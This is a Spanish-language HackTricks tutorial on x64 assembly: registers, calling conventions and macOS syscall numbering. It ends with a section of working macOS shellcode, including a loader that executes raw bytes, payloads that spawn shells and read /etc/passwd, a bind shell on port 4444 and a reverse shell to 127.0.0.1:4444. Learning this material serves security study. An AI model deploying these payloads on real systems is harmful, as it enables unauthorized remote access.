# <span class="translation-source-anchor" id="introduction-to-x64"></span>Introducción a x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Introducción a x64**

x64, también conocido como x86-64 o AMD64, es la extensión de 64 bits de la arquitectura del conjunto de instrucciones x86. Sigue siendo predominante en la informática de escritorio y de servidores, y es la arquitectura que usan los Mac basados en Intel; los Mac con Apple Silicon usan arm64. Los manuales de arquitectura de Intel definen los registros, el conjunto de instrucciones y los modos de operación que se resumen a continuación. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Registros**

x64 amplía la arquitectura x86 e incluye **16 registros de propósito general** denominados `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` y desde `r8` hasta `r15`. Cada uno puede almacenar un valor de **64 bits** (8 bytes). Estos registros también tienen subregistros de 32, 16 y 8 bits para mantener la compatibilidad y realizar tareas específicas.

1. **`rax`** : se usa tradicionalmente para los **valores de retorno** de las funciones.
2. **`rbx`** : se usa a menudo como **registro base** para las operaciones de memoria.
3. **`rcx`** : se usa habitualmente para los **contadores de bucle**.
4. **`rdx`** : se usa para diversas funciones, incluidas las operaciones aritméticas extendidas.
5. **`rbp`** : **puntero base** del marco de pila.
6. **`rsp`** : **puntero de pila**, que lleva la cuenta de la parte superior de la pila.
7. **`rsi`** y **`rdi`** : se usan como índices de **origen** y **destino** en operaciones con cadenas y memoria.
8. **`r8`** a **`r15`** : registros de propósito general adicionales introducidos en x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Convención de llamada**

La convención de llamada de x64 varía según el sistema operativo. Por ejemplo:

- **Windows**: los primeros **cuatro parámetros** se pasan en los registros **`rcx`**, **`rdx`**, **`r8`** y **`r9`**. Los parámetros restantes se insertan en la pila. El valor de retorno se almacena en **`rax`**.
- **System V (de uso común en sistemas tipo UNIX)**: los primeros **seis parámetros enteros o de puntero** se pasan en los registros **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, y **`r9`**. El valor de retorno también se almacena en **`rax`**.

Si la función tiene más de seis entradas, **las restantes se pasan en la pila**. **RSP**, el puntero de pila, debe estar **alineado a 16 bytes**; esto significa que la dirección a la que apunta debe ser divisible por 16 antes de realizar cualquier llamada. Esto significa que normalmente tendríamos que asegurarnos de que RSP esté correctamente alineado en nuestro shellcode antes de hacer una llamada a función. Sin embargo, en la práctica, las llamadas al sistema suelen funcionar aunque no se cumpla este requisito.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convención de llamada en Swift

Swift tiene su propia **convención de llamada** que se puede encontrar en [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Instrucciones comunes**

Las instrucciones x64 ofrecen un amplio conjunto, mantienen la compatibilidad con instrucciones x86 anteriores e incorporan otras nuevas.

- **`mov`**: **Mueve** un valor de un **registro** o una **ubicación de memoria** a otro.
  - Ejemplo: `mov rax, rbx` — Mueve el valor de `rbx` a `rax`.
- **`push`** y **`pop`**: Apilan o desapilan valores en la **pila**.
  - Ejemplo: `push rax` — Apila en la pila el valor de `rax`.
  - Ejemplo: `pop rax` — Desapila el valor superior de la pila y lo guarda en `rax`.
- **`add`** y **`sub`**: Operaciones de **suma** y **resta** .
  - Ejemplo: `add rax, rcx` — Suma los valores de `rax` y `rcx` y guarda el resultado en `rax`.
- **`mul`** y **`div`**: Operaciones de **multiplicación** y **división** . Nota: estas instrucciones tienen comportamientos específicos en cuanto al uso de operandos.
- **`call`** y **`ret`**: Se usan para **llamar** funciones y **volver de ellas**.
- **`int`**: Se usa para activar una **interrupción** de software. Por ejemplo, `int 0x80` se usaba para las llamadas al sistema en Linux x86 de 32 bits.
- **`cmp`**: **Compara** dos valores y establece las banderas de la CPU según el resultado.
  - Ejemplo: `cmp rax, rdx` — Compara `rax` con `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: Instrucciones de **salto condicional** que cambian el flujo de control según los resultados de un `cmp` o una prueba anterior.
  - Ejemplo: después de una instrucción `cmp rax, rdx`, `je label` — Salta a `label` si `rax` es igual a `rdx`.
- **`syscall`**: Se usa para las **llamadas al sistema** en algunos sistemas x64 (como los Unix modernos).
- **`sysenter`**: Una instrucción optimizada de **llamada al sistema** en algunas plataformas.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prólogo de función**

1. **Guardar el antiguo puntero base**: `push rbp` (guarda el puntero base del llamador)
2. **Mover el puntero de pila actual al puntero base**: `mov rbp, rsp` (configura el nuevo puntero base de la función actual)
3. **Reservar espacio en la pila para las variables locales**: `sub rsp, <size>` (donde `<size>` es el número de bytes necesarios)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Epílogo de la función**

1. **Mover el puntero base actual al puntero de pila**: `mov rsp, rbp` (libera las variables locales)
2. **Sacar de la pila el antiguo puntero base**: `pop rbp` (restaura el puntero base del llamador)
3. **Retornar**: `ret` (devuelve el control al llamador)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>llamadas al sistema

Hay diferentes clases de llamadas al sistema; puedes [**encontrarlas aquí**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h):

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Luego, puedes encontrar el número de cada llamada al sistema [**en esta URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master):

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Así que, para llamar a la llamada al sistema `open` (**5**) de la **clase Unix/BSD** , debes sumarle: `0x2000000`

Por lo tanto, el número de llamada al sistema para llamar a open sería `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Códigos de shell

Para compilar:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Para extraer los bytes:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Código C para probar el shellcode</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Consola

Los siguientes ejemplos mínimos invocan `execve` usando la convención de llamadas al sistema de macOS x86-64:

Para ver la implementación ARM64 correspondiente y el código fuente original del shellcode, consulta la [página de ensamblador básico ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Leer con cat

El objetivo es ejecutar `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`, así que el segundo argumento (x1) es una matriz de parámetros (que en memoria constituye una pila de direcciones).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Invocar un comando con sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell enlazada

Shell bind desde [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) en **el puerto 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa

Shell inversa desde [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Shell inversa hacia **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Intel - Manuales para desarrolladores de software de arquitecturas Intel 64 e IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - Shellcode de shell bind TCP 4444 para macOS (sin nulos)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - Shellcode de shell inversa 127.0.0.1:4444 para macOS](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
